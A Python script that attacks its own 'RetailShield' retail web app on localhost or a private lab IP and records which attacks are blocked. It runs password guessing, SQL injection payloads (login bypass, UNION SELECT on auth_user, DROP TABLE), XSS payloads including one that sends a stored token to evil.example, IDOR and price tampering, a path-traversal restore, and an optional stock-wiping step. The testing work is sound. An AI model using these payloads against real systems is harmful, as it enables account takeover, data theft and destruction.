import argparse
import ipaddress
import json
import re
import sys
import time
import urllib.error
import urllib.request
from datetime import datetime
from urllib.parse import quote, urlparse

DEMO_PASSWORD = "Demo@Shield2026"

BRUTE_FORCE_VICTIM = "Karachi_staff"
ATTACKER_STAFF = "lahore_staff"
ATTACKER_ADMIN = "islamabad_admin"
ATTACKER_CUSTOMER = "ali_raza"

PASSWORD_LIST = ["123456", "password", "karachi123", "admin@123", "Pakistan@1",
                 "qwerty", DEMO_PASSWORD, "letmein"]

SAFE_HOSTS = {"localhost", "127.0.0.1", "::1"}

results = []


def call(base, method, path, data=None, token=None):
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(base + path, data=body, method=method)
    req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", f"Token {token}")
    try:
        with urllib.request.urlopen(req, timeout=15) as res:
            raw = res.read().decode() or "null"
            return res.status, json.loads(raw), dict(res.headers)
    except urllib.error.HTTPError as err:
        raw = err.read().decode() or "null"
        try:
            answer = json.loads(raw)
        except json.JSONDecodeError:
            answer = raw[:200]
        return err.code, answer, dict(err.headers)


def record(attack, test, expected, got, blocked, verdict=None):
    verdict = verdict or ("BLOCKED (safe)" if blocked else "VULNERABLE!")
    results.append({"attack": attack, "test": test, "expected": expected, "got": got, "verdict": verdict})
    mark = "[OK]  " if blocked else "[FAIL]"
    print(f"  {mark} {test}\n         got: {got}")


def short(answer):
    text = json.dumps(answer) if not isinstance(answer, str) else answer
    return text if len(text) < 110 else text[:107] + "..."


def login(base, username, password):
    status, answer, _ = call(base, "POST", "/api/login/", {"username": username, "password": password})
    if status == 200:
        return answer["token"]
    print(f"\n  Could not log in as {username} ({status}: {short(answer)}).")
    if status == 403 and "blocked" in short(answer):
        print("  This computer's IP is BLOCKED. Unblock it in Security Center, or run in backend:")
        print("     python manage.py unblock --all")
        return None
    print("  Check the user exists (python manage.py seed_demo) and is not locked,")
    print("  or change the names/passwords at the top of this file.")
    return None


def heading(number, title):
    print("\n" + "=" * 70 + f"\nATTACK {number}: {title}\n" + "=" * 70)


def attack_1_password_guessing(base):
    heading(1, f"Password guessing against '{BRUTE_FORCE_VICTIM}'")
    name = "1. Password guessing"
    for number, guess in enumerate(PASSWORD_LIST, start=1):
        status, answer, _ = call(base, "POST", "/api/login/",
                                 {"username": BRUTE_FORCE_VICTIM, "password": guess})
        is_real = guess == DEMO_PASSWORD
        label = f"Try {number}: '{guess}'" + ("  <- the REAL password" if is_real else "")
        if status == 200:
            record(name, label, "refused", f"{status} LOGGED IN, attacker got a token", blocked=False)
            return
        if status == 403:
            record(name, label, "403 IP blocked", f"{status} {short(answer)}", blocked=True)
            print("\n  This IP is now BLOCKED (account was attacked again after its lock ended).")
            print("  To run the other attacks: python manage.py unblock --all")
            return
        if status == 429:
            record(name, label, "429 account locked", f"{status} {short(answer)}", blocked=True)
        else:
            record(name, label, "400 wrong password", f"{status} {short(answer)}", blocked=True)
    print("\n  Result: after 5 wrong tries the account is LOCKED for 15 minutes,")
    print("  so even the real password is refused. Every try is in the Audit Log.")
    print(f"  (Super Admin can unlock '{BRUTE_FORCE_VICTIM}' in Security Center or on the Audit Logs page.)")


def attack_1b_repeat_attack(base):
    heading("1b", f"Attacker comes back after the lock on '{BRUTE_FORCE_VICTIM}' ends")
    name = "1b. Repeat attack"
    status, answer, _ = call(base, "POST", "/api/login/", {"username": BRUTE_FORCE_VICTIM, "password": "wrong-0"})
    text = short(answer)
    if status != 429:
        print(f"  The account is not locked right now ({status} {text}). Run attack 1 first.")
        return
    found = re.search(r"in (\d+) minute", text)
    minutes = int(found.group(1)) if found else 15
    print(f"  Account is locked. Waiting {minutes} minute(s) for the lock to end...")
    print("  (Tip for the demo: start the backend with  set LOGIN_LOCK_MINUTES=1  so this takes 1 minute.)")
    time.sleep(minutes * 60 + 5)
    for number, guess in enumerate(["summer2026", "karachi@123", "admin123"], start=1):
        status, answer, _ = call(base, "POST", "/api/login/", {"username": BRUTE_FORCE_VICTIM, "password": guess})
        label = f"After the lock, try {number}: '{guess}'"
        if status == 200:
            record(name, label, "refused", f"{status} LOGGED IN", blocked=False)
            return
        if status == 403:
            record(name, label, "403 IP blocked", f"{status} {short(answer)}", blocked=True)
            print("\n  Result: IP BLOCKED for 24 hours, account locked longer, an incident was created")
            print("  and the Super Admin got an alert (bell). Check Security Center.")
            print("  Recover: Security Center -> Unblock, or  python manage.py unblock --all")
            return
        record(name, label, "400 wrong password", f"{status} {short(answer)}", blocked=True)
    record(name, "IP block after repeat attack", "403 IP blocked", "still not blocked", blocked=False)


def attack_2_sql_injection(base):
    heading(2, "SQL injection (login box and product search box)")
    name = "2. SQL injection"

    for payload in ["' OR '1'='1' --", "admin' --", "\" OR \"\"=\""]:
        status, answer, _ = call(base, "POST", "/api/login/", {"username": payload, "password": "anything"})
        record(name, f"Login bypass with username  {payload}", "400, not logged in",
               f"{status} {short(answer)}", blocked=status != 200)

    token = login(base, ATTACKER_STAFF, DEMO_PASSWORD)
    if not token:
        return
    status, own, _ = call(base, "GET", "/api/products/", token=token)
    own_branch = {p["branch_name"] for p in own}
    print(f"  Normal list for {ATTACKER_STAFF}: {len(own)} products, branch: {', '.join(own_branch)}")
    payloads = ["' OR '1'='1", "' OR 1=1 --", "%' OR branch_id<>0 --",
                "' UNION SELECT username, password, 1, 1, 1, 1, 1 FROM auth_user --",
                "'; DROP TABLE inventory_product; --"]
    for payload in payloads:
        status, rows, _ = call(base, "GET", "/api/products/?search=" + quote(payload), token=token)
        if status >= 500:
            record(name, f"Search  {payload}", "no crash", f"{status} SERVER ERROR (SQL broke)", blocked=False)
            continue
        leaked = [r for r in rows if r.get("branch_name") not in own_branch] if isinstance(rows, list) else []
        safe = status == 200 and not leaked and len(rows) <= len(own)
        record(name, f"Search  {payload}", "0 rows, own branch only",
               f"{status}, {len(rows)} rows, other-branch rows: {len(leaked)}", blocked=safe)

    status, after, _ = call(base, "GET", "/api/products/", token=token)
    record(name, "Products table still there after DROP TABLE try", f"{len(own)} products",
           f"{status}, {len(after) if isinstance(after, list) else after} products", blocked=status == 200)


def attack_3_xss(base):
    heading(3, "XSS: saving script code that would run in other users' browsers")
    name = "3. XSS"
    token = login(base, ATTACKER_ADMIN, DEMO_PASSWORD)
    if not token:
        return
    _, own, _ = call(base, "GET", "/api/products/", token=token)
    branch_id = own[0]["branch"] if own else None
    payloads = ["<script>alert('hacked')</script>",
                "<img src=x onerror=alert(document.cookie)>",
                "<svg onload=fetch('http://evil.example/'+localStorage.token)>"]
    for number, payload in enumerate(payloads, start=1):
        status, answer, _ = call(base, "POST", "/api/products/",
                                 {"name": payload, "sku": f"XSS-{number}", "price": "1", "stock": 1,
                                  "branch": branch_id}, token=token)
        record(name, f"Product name  {payload}", "400 refused, nothing saved",
               f"{status} {short(answer)}", blocked=status == 400)

    status, answer, _ = call(base, "PATCH", "/api/profile/", {"first_name": payloads[0]}, token=token)
    record(name, "Profile first name  <script>...", "400 refused", f"{status} {short(answer)}", blocked=status == 400)

    status, _, headers = call(base, "GET", "/api/me/", token=token)
    csp = headers.get("Content-Security-Policy", "")
    record(name, "Content-Security-Policy header is sent", "script-src 'self'",
           csp[:90] or "header missing", blocked="script-src 'self'" in csp)


def attack_4_access_control(base):
    heading(4, f"Broken access control: staff user '{ATTACKER_STAFF}' tries to go outside their branch/role")
    name = "4. Access control"

    status, answer, _ = call(base, "GET", "/api/products/")
    record(name, "Read products with NO login", "401", f"{status} {short(answer)}", blocked=status == 401)
    status, answer, _ = call(base, "GET", "/api/products/", token="0" * 40)
    record(name, "Read products with a FAKE token", "401", f"{status} {short(answer)}", blocked=status == 401)

    token = login(base, ATTACKER_STAFF, DEMO_PASSWORD)
    if not token:
        return
    _, own, _ = call(base, "GET", "/api/products/", token=token)
    own_ids = {p["id"] for p in own}
    own_branch = {p["branch_name"] for p in own}

    first, last = min(own_ids, default=1), max(own_ids, default=1)
    guesses = range(max(1, first - 40), last + 41)
    other_branch_hits, other_ids = 0, []
    for product_id in guesses:
        status, answer, _ = call(base, "GET", f"/api/products/{product_id}/", token=token)
        if status == 200 and answer.get("branch_name") not in own_branch:
            other_branch_hits += 1
        if status == 404 and product_id not in own_ids:
            other_ids.append(product_id)
    other_ids.sort(key=lambda i: abs(i - last))
    record(name, f"Guess product ids {guesses.start}-{guesses.stop - 1} to read other branches", "0 other-branch products",
           f"{other_branch_hits} other-branch products readable", blocked=other_branch_hits == 0)

    if other_ids:
        target = other_ids[0]
        status, answer, _ = call(base, "PATCH", f"/api/products/{target}/", {"stock": 0}, token=token)
        record(name, f"Set stock=0 on product id {target} (not our branch)", "404", f"{status} {short(answer)}",
               blocked=status in (403, 404))
        status, answer, _ = call(base, "DELETE", f"/api/products/{target}/", token=token)
        record(name, f"Delete product id {target} (not our branch)", "403/404", f"{status} {short(answer)}",
               blocked=status in (403, 404))

    if other_ids:
        status, answer, _ = call(base, "POST", "/api/sales/", {"product": other_ids[0], "quantity": 1}, token=token)
        record(name, f"Sell product id {other_ids[0]} of another branch", "400 refused",
               f"{status} {short(answer)}", blocked=status in (400, 403, 404))
    cheap = next((p for p in own if p["stock"] > 1), None)
    if cheap:
        status, answer, _ = call(base, "POST", "/api/sales/",
                                 {"product": cheap["id"], "quantity": 1, "unit_price": "1.00", "total": "1.00"}, token=token)
        got_price = answer.get("unit_price") if isinstance(answer, dict) else None
        record(name, f"Buy {cheap['name']} for Rs 1 (fake unit_price)", f"server uses real price Rs {cheap['price']}",
               f"{status}, charged Rs {got_price}", blocked=got_price == cheap["price"] or status == 400)

    checks = [
        ("GET", "/api/users/", None, "List all users"),
        ("POST", "/api/users/", {"username": "hacker_admin", "password": "Hacker@12345",
                                  "role": "super_admin", "branch": 1}, "Create myself a super admin"),
        ("POST", "/api/branches/", {"name": "Hacker Branch", "city": "Nowhere"}, "Create a branch"),
        ("GET", "/api/audit-logs/", None, "Read the audit logs"),
        ("GET", "/api/backups/", None, "List backups"),
        ("POST", "/api/backups/create/", {}, "Make a backup"),
        ("POST", "/api/backups/restore/", {"filename": "../../backend/db.sqlite3",
                                           "confirm": "../../backend/db.sqlite3"}, "Restore a backup (path trick)"),
        ("POST", "/api/suppliers/", {"name": "Fake Supplier"}, "Add a supplier"),
    ]
    for method, path, data, label in checks:
        status, answer, _ = call(base, method, path, data, token=token)
        record(name, f"{label}  ({method} {path})", "403 forbidden", f"{status} {short(answer)}",
               blocked=status in (401, 403, 404))


def attack_6_online_shop(base):
    heading(6, f"Online shop: customer '{ATTACKER_CUSTOMER}' tries other people's orders and fake prices")
    name = "6. Online shop"
    token = login(base, ATTACKER_CUSTOMER, DEMO_PASSWORD)
    if not token:
        return

    for path in ["/api/products/", "/api/users/", "/api/orders/", "/api/payments/", "/api/reports/sales/",
                 "/api/security/overview/"]:
        status, answer, _ = call(base, "GET", path, token=token)
        record(name, f"Customer opens staff API {path}", "403 forbidden", f"{status} {short(answer)}",
               blocked=status in (401, 403))

    _, mine, _ = call(base, "GET", "/api/my/orders/", token=token)
    own = {o["id"] for o in mine} if isinstance(mine, list) else set()
    leaked = []
    for guess in range(1, 81):
        if guess in own:
            continue
        status, answer, _ = call(base, "GET", f"/api/my/orders/{guess}/", token=token)
        if status == 200:
            leaked.append(guess)
    record(name, "Guess order ids 1-80 to read other customers' orders", "0 other orders (404)",
           f"{len(leaked)} other orders readable {leaked[:5]}", blocked=not leaked)
    other = next((g for g in range(1, 81) if g not in own), None)
    if other:
        status, answer, _ = call(base, "POST", f"/api/my/orders/{other}/cancel/", {}, token=token)
        record(name, f"Cancel order id {other} (someone else's)", "404", f"{status} {short(answer)}", blocked=status == 404)

    _, branches, _ = call(base, "GET", "/api/shop/branches/", token=token)
    _, addresses, _ = call(base, "GET", "/api/my/addresses/", token=token)
    if not branches or not addresses:
        return
    _, products, _ = call(base, "GET", f"/api/shop/products/?branch={branches[0]['id']}", token=token)
    item = next((p for p in products if p["stock"] >= 5), None)
    if item is None:
        return
    call(base, "DELETE", "/api/cart/", token=token)
    status, cart, _ = call(base, "POST", "/api/cart/", {"product": item["id"], "quantity": 1, "price": "1.00"}, token=token)
    status, order, _ = call(base, "POST", "/api/checkout/", {"address": addresses[0]["id"], "payment_method": "cod",
                                                              "total": "1.00", "subtotal": "1.00", "delivery_fee": "0"},
                            token=token)
    if status == 201:
        real = float(order["subtotal"]) == float(item["price"])
        record(name, f"Buy {item['name']} for Rs 1 (fake price and total)", f"server uses Rs {item['price']}",
               f"{status}, charged Rs {order['subtotal']} + delivery", blocked=real)
        call(base, "POST", f"/api/my/orders/{order['id']}/cancel/", {}, token=token)
    else:
        record(name, f"Buy {item['name']} for Rs 1 (fake price and total)", "refused or real price",
               f"{status} {short(order)}", blocked=True)

    status, answer, _ = call(base, "POST", "/api/cart/", {"product": item["id"], "quantity": -5}, token=token)
    record(name, "Add quantity -5 (to get money back)", "400", f"{status} {short(answer)}", blocked=status == 400)
    status, answer, _ = call(base, "POST", "/api/cart/", {"product": item["id"], "quantity": 100000}, token=token)
    record(name, "Add quantity 100000", "400", f"{status} {short(answer)}", blocked=status == 400)
    own_addresses = {a["id"] for a in addresses}
    foreign = next(i for i in range(1, 200) if i not in own_addresses)
    call(base, "POST", "/api/cart/", {"product": item["id"], "quantity": 1}, token=token)
    status, answer, _ = call(base, "POST", "/api/checkout/", {"address": foreign, "payment_method": "cod"}, token=token)
    record(name, f"Checkout to address id {foreign} (another customer's)", "400 refused", f"{status} {short(answer)}",
           blocked=status == 400)
    call(base, "DELETE", "/api/cart/", token=token)


def attack_5_damage(base):
    heading(5, f"Insider damage: stolen password of '{ATTACKER_ADMIN}' sets all stock to 0")
    print("  This REALLY changes the (dummy) data. Make a backup first:")
    print("  log in as Super Admin -> Backups -> Backup Now.")
    if input("  Type YES to continue: ").strip() != "YES":
        print("  Cancelled, nothing changed.")
        return
    name = "5. Insider damage"
    token = login(base, ATTACKER_ADMIN, DEMO_PASSWORD)
    if not token:
        return
    _, products, _ = call(base, "GET", "/api/products/", token=token)
    changed = 0
    for p in products:
        status, _, _ = call(base, "PATCH", f"/api/products/{p['id']}/", {"stock": 0, "price": "1.00"}, token=token)
        changed += status == 200
    record(name, f"Set stock 0 and price 1.00 on {len(products)} products", "damage happens (stolen password)",
           f"{changed} products changed", blocked=False,
           verdict="DAMAGE DONE (next: detect in logs + restore backup)")
    print("\n  The damage is done. Now be the DEFENDER:")
    print("   1. Super Admin -> Audit Logs: search PRODUCT_UPDATE, note the user, time and IP.")
    print(f"   2. Users -> Deactivate {ATTACKER_ADMIN} (this also logs them out).")
    print("   3. Backups -> Verify the backup you made -> Restore it.")
    print("   4. Products: stock and prices are back. Audit Logs: the attack rows are still there,")
    print(f"      and {ATTACKER_ADMIN} stays deactivated (a restore never brings back a blocked account).")


def save_results(base):
    stamp = datetime.now()
    path = f"attack_results_{stamp:%Y%m%d_%H%M%S}.md"
    blocked = sum(r["verdict"].startswith("BLOCKED") for r in results)
    lines = [f"# RetailShield attack results", "",
             f"* Date: {stamp:%Y-%m-%d %H:%M:%S}", f"* Target: {base} (our own PC, dummy data)",
             f"* Tests: {len(results)}, blocked: {blocked}, not blocked: {len(results) - blocked}", "",
             "| Attack | Test | Expected | Got | Verdict |", "|---|---|---|---|---|"]
    for r in results:
        cells = [r[k].replace("|", "\\|") for k in ("attack", "test", "expected", "got", "verdict")]
        lines.append("| " + " | ".join(cells) + " |")
    with open(path, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")
    print("\n" + "=" * 70)
    print(f"DONE: {len(results)} tests, {blocked} blocked, {len(results) - blocked} not blocked.")
    print(f"Results saved to {path}  (put this table in the attacker report)")


def main():
    parser = argparse.ArgumentParser(description="Attack OUR OWN RetailShield on this computer only.")
    parser.add_argument("--url", default="http://127.0.0.1:8000", help="backend address (default 127.0.0.1:8000)")
    parser.add_argument("--only", type=int, choices=[1, 2, 3, 4, 6], help="run just one attack")
    parser.add_argument("--damage", action="store_true", help="run attack 5 (changes dummy data)")
    parser.add_argument("--repeat", action="store_true",
                        help="attack 1b: wait for the lock to end and attack again (blocks this PC's IP)")
    parser.add_argument("--lab", action="store_true",
                        help="allow a private lab address such as a VM (192.168.x.x / 10.x.x.x), never the internet")
    args = parser.parse_args()

    base = args.url.rstrip("/")
    host = urlparse(base).hostname
    if host not in SAFE_HOSTS:
        try:
            private = ipaddress.ip_address(host).is_private
        except ValueError:
            private = False
        if not (args.lab and private):
            sys.exit(f"Refused: {host} is not this computer. Only attack your OWN system (localhost),\n"
                     "or a VM in your own lab with --lab (private IP address only).")
        if input(f"{host} is a lab machine. Is it yours (or your assigned group's, with permission)? Type YES: ") != "YES":
            sys.exit("Cancelled.")

    try:
        call(base, "GET", "/api/me/")
    except urllib.error.URLError:
        sys.exit(f"Cannot reach {base}. Start the backend first:  python manage.py runserver")

    print(f"Target: {base}  (own system, dummy data only)")
    if args.damage:
        attack_5_damage(base)
    elif args.repeat:
        attack_1b_repeat_attack(base)
    else:
        attacks = {1: attack_1_password_guessing, 2: attack_2_sql_injection,
                   3: attack_3_xss, 4: attack_4_access_control, 6: attack_6_online_shop}
        for number, attack in attacks.items():
            if args.only in (None, number):
                attack(base)
    if results:
        save_results(base)


if __name__ == "__main__":
    main()
